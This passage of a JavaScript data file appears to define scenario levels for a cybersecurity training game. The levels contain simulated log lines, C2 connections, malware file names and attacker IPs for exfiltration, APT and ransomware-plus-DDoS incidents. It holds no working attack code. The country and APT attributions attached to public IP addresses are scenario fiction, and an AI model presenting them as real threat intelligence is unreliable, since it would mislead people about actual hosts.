      { time: '01:44:18', type: 'AUTH', level: 'CRITICAL', message: 'sysadmin accessed domain controller — no change window scheduled', suspicious: true },
      { time: '01:44:33', type: 'SYS', level: 'CRITICAL', message: 'New admin account created: "support_backup" — unauthorized', suspicious: true },
      { time: '01:45:01', type: 'DB', level: 'CRITICAL', message: 'Full database backup initiated by sysadmin — destination: external FTP', suspicious: true },
      { time: '01:45:44', type: 'SYS', level: 'CRITICAL', message: 'Application event logs CLEARED by sysadmin', suspicious: true },
      { time: '01:46:02', type: 'NET', level: 'CRITICAL', message: '8.4GB transferred to 45.33.32.156 (FTP server, Russia)', suspicious: true },
      { time: '01:47:11', type: 'SYS', level: 'WARNING', message: 'VPN session disconnected — attacker exit', suspicious: true },
      { time: '09:02:44', type: 'AUTH', level: 'INFO', message: 'Normal login: jane.doe from office IP 10.0.0.5', suspicious: false },
      { time: '09:15:30', type: 'NET', level: 'INFO', message: 'Normal outbound traffic to Microsoft 365 services', suspicious: false },
    ],
    ips: [
      { ip: '198.51.100.23', country: 'CN', type: 'VPN Login Source', risk: 'CRITICAL', attempts: 1 },
      { ip: '45.33.32.156', country: 'RU', type: 'Data Exfiltration FTP', risk: 'CRITICAL', attempts: 1 },
    ],
    scenarioAlert: 'Overnight incident detected — admin account used at 1:44 AM, database stolen, logs cleared. Reconstruct the timeline.',
  },

  19: {
    connections: [
      { src: '10.0.0.15', dst: '185.220.101.47', port: 443, proto: 'TCP', bytes: '4.2GB', status: 'ESTABLISHED', suspicious: true, label: '⚠ APT Backdoor #1 (C2)' },
      { src: '10.0.0.22', dst: '197.231.221.211', port: 8443, proto: 'TCP', bytes: '2.1GB', status: 'ESTABLISHED', suspicious: true, label: '⚠ APT Backdoor #2 (C2)' },
      { src: '10.0.0.44', dst: '185.220.101.47', port: 53, proto: 'DNS', bytes: '890MB', status: 'ESTABLISHED', suspicious: true, label: '⚠ DNS Tunneling C2' },
      { src: '10.0.0.88', dst: '91.108.4.100', port: 443, proto: 'TCP', bytes: '1.4GB', status: 'ESTABLISHED', suspicious: true, label: '⚠ APT Backdoor #3' },
    ],
    threats: [
      { name: 'svchost_persist.dll', threat: 'APT.Backdoor.Primary', path: 'C:\\Windows\\System32\\', risk: 'CRITICAL' },
      { name: 'wmi_implant.mof', threat: 'APT.Persistence.WMI', path: 'C:\\Windows\\System32\\wbem\\', risk: 'CRITICAL' },
      { name: 'dns_tunnel.dll', threat: 'APT.C2.DNSTunnel', path: 'C:\\Windows\\SysWOW64\\', risk: 'CRITICAL' },
      { name: 'reg_persistence.exe', threat: 'APT.Persistence.Registry', path: 'C:\\Windows\\Temp\\', risk: 'HIGH' },
    ],
    logs: [
      { time: '18 MONTHS AGO', type: 'AUTH', level: 'WARNING', message: 'Initial compromise via VPN zero-day CVE-2023-XXXX', suspicious: true },
      { time: '17 MONTHS AGO', type: 'PRIV', level: 'CRITICAL', message: 'Lateral movement across 44 hosts — living off the land techniques', suspicious: true },
      { time: '12 MONTHS AGO', type: 'FILE', level: 'CRITICAL', message: 'IP theft: R&D blueprints exfiltrated (classified projects)', suspicious: true },
      { time: '6 MONTHS AGO', type: 'SYS', level: 'CRITICAL', message: '3 persistent backdoors installed with encrypted C2 channels', suspicious: true },
      { time: 'TODAY', type: 'IDS', level: 'CRITICAL', message: 'APT29 (Cozy Bear) attribution — IoCs match known nation-state TTPs', suspicious: true },
    ],
    ips: [
      { ip: '185.220.101.47', country: 'RU', type: 'APT C2 Server #1', risk: 'CRITICAL', attempts: 1 },
      { ip: '197.231.221.211', country: 'RU', type: 'APT C2 Server #2', risk: 'CRITICAL', attempts: 1 },
      { ip: '91.108.4.100', country: 'RU', type: 'APT C2 Server #3', risk: 'CRITICAL', attempts: 1 },
    ],
    scenarioAlert: '🚨 NATION-STATE APT — 18 months of persistent access. 3 active backdoors. Attribution: APT29 (Cozy Bear). Immediate remediation required.',
  },

  20: {
    connections: [
      { src: '185.220.0.0/16', dst: '10.0.0.1', port: 443, proto: 'TCP', bytes: '45GB', status: 'DDOS', suspicious: true, label: '⚠ DDoS: 850 Gbps Attack' },
      { src: '10.0.0.0/24', dst: '185.149.120.3', port: 443, proto: 'TCP', bytes: '12GB', status: 'EXFIL', suspicious: true, label: '⚠ Ransomware Exfiltration' },
      { src: '10.0.0.99', dst: '10.0.0.0/24', port: 445, proto: 'SMB', bytes: '8GB', status: 'SPREAD', suspicious: true, label: '⚠ Ransomware Lateral Spread' },
      { src: '198.51.100.23', dst: '10.0.0.1', port: 3389, proto: 'TCP', bytes: '2.4GB', status: 'ADMIN', suspicious: true, label: '⚠ Rogue Admin RDP Access' },
    ],
    threats: [
      { name: 'TOTAL_SIEGE.exe', threat: 'Ransomware.BlackCat.Coordinated', path: 'C:\\Windows\\Temp\\', risk: 'CRITICAL' },
      { name: 'ddos_agent.dll', threat: 'DDoS.Botnet.Volumetric', path: 'C:\\Windows\\System32\\', risk: 'CRITICAL' },
      { name: 'rogue_admin.exe', threat: 'Backdoor.AdminAccount.Creation', path: 'C:\\Windows\\Temp\\', risk: 'CRITICAL' },
    ],
    logs: [
      { time: '00:00:01', type: 'NET', level: 'CRITICAL', message: '🚨 DDoS ATTACK: 850 Gbps volumetric flood detected — network saturation 94%', suspicious: true },
      { time: '00:00:15', type: 'PROC', level: 'CRITICAL', message: '🚨 RANSOMWARE: TOTAL_SIEGE.exe beginning encryption across all drives', suspicious: true },
      { time: '00:00:22', type: 'AUTH', level: 'CRITICAL', message: '🚨 ROGUE ACCOUNT: "emergency_admin" created with Domain Admin privileges', suspicious: true },
      { time: '00:00:33', type: 'NET', level: 'CRITICAL', message: '🚨 EXFILTRATION: 12GB outbound to 185.149.120.3 — double extortion', suspicious: true },
      { time: '00:01:44', type: 'SYS', level: 'CRITICAL', message: '🚨 72 of 89 servers now unreachable — cascading failures', suspicious: true },
    ],
    ips: [
      { ip: '185.220.0.0/16', country: 'MULTI', type: 'DDoS Botnet (850 Gbps)', risk: 'CRITICAL', attempts: 99999 },
      { ip: '185.149.120.3', country: 'RU', type: 'Ransomware Exfil Server', risk: 'CRITICAL', attempts: 1 },
      { ip: '198.51.100.23', country: 'CN', type: 'Rogue Admin RDP', risk: 'CRITICAL', attempts: 1 },
    ],
    scenarioAlert: '🚨🚨 TOTAL SYSTEM SIEGE — Simultaneous DDoS (850 Gbps) + Ransomware + Credential Theft + Rogue Admin. DEFCON 1.',
  },
};
